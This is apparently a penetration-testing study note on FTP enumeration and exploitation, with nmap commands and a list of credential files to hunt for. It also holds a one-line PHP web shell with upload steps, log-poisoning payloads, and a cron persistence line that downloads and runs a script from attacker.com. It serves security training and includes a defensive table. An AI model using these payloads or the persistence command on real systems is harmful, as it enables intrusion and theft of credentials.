```markdown
---
tags:
  - cpts
  - penetration-testing
  - ftp-enumeration
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# FTP (File Transfer Protocol) Enumeration

> **🎯 Objective:** Understand and perform enumeration of FTP services to identify vulnerabilities.

---

## 📋 Overview

FTP is a TCP-based protocol used for transferring files between hosts. It operates on port 21 for control connections, with data transfers typically using port 20 in active mode or dynamically assigned ports in passive mode. This section covers the basics of FTP, common servers, and enumeration techniques.

**Key Concepts:**
- **FTP Characteristics**: Ports, authentication methods, modes (active/passive).
- **Common FTP Servers**: vsftpd, ProFTPD, Pure-FTPd.
- **Enumeration Techniques**: Nmap scripts, manual testing, SSL/TLS analysis.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo nmap -sV -p21 -sC -A target_ip
```

### Service-Specific Enumeration
```bash
sudo nmap -p21 --script ftp-* target_ip
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Anonymous FTP access allowed | Unauthorized file access/upload | High |
| Clear-text authentication used | Credential interception | Medium |
| Directory traversal possible | Access outside FTP root | High |
| Write permissions granted | Web shell upload, RCE | Critical |

### Misconfiguration Checklist
- [ ] Allow anonymous login (`anonymous_enable=YES`)
- [ ] No password required for anonymous access (`no_anon_password=YES`)
- [ ] World-writable files/directories
- [ ] Recursive directory listing enabled

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Web Shell Upload
```bash
# Create PHP web shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload to web-accessible FTP directory
ftp> put shell.php

# Access via web browser
http://target.com/ftp_dir/shell.php?cmd=id
```

### Attack Vector 2: Log Poisoning
```bash
# Inject code in FTP logs via username
ftp target_ip
# Username: <?php system($_GET['cmd']); ?>

# Include FTP log in LFI
http://target.com/page.php?file=/var/log/vsftpd.log&cmd=id
```

### Attack Vector 3: Configuration Exploitation
```bash
# Exploit writable config
ftp> put malicious.conf vsftpd.conf

# Service restart triggers malicious config
# Potential RCE or privilege escalation
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for writable system files
find / -type f -perm -2 -print

# Exploit writable configuration files
vi /etc/vsftpd.conf
:wq
systemctl restart vsftpd
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
crontab -e
* * * * * wget http://attacker.com/payload.sh -O /tmp/payload.sh && chmod +x /tmp/payload.sh && /tmp/payload.sh

# Move laterally using stolen credentials
ssh user@target_ip
```

---

## 🗺️ Exam Mental Model

```text
FTP -> Ports 21/20 -> Nmap FTP Scripts -> Anonymous Access -> Clear-text Auth -> Directory Traversal -> Web Shell Upload -> Log Poisoning -> Config Exploitation
```

> [!SUCCESS] FTP Rule of Thumb
> Always check for anonymous access and clear-text authentication.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Anonymous FTP login | `ftp-anon` Nmap script | Disable anonymous access, use strong auth |
| Clear-text credentials | Network sniffing | Use FTPS/SFTP for encryption |
| Directory traversal | Manual testing | Restrict file permissions, chroot users |
| Web shell upload | File integrity monitoring | Limit write permissions, monitor logs |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Perform anonymous access and clear-text authentication checks.
> 2. Use Nmap FTP scripts for automated enumeration.
> 3. Restrict file permissions to prevent directory traversal and web shell uploads.

---

## 🔗 Related Topics

- [[FTP Security]]
- [[Nmap Scripts]]
- [[Penetration Testing]]

---

## 🧪 Practice

- [ ] HTB Room: FTP Enumeration
- [ ] CTF Challenge: Web Shell Upload via FTP
- [ ] Reproduce exploit manually without tools
```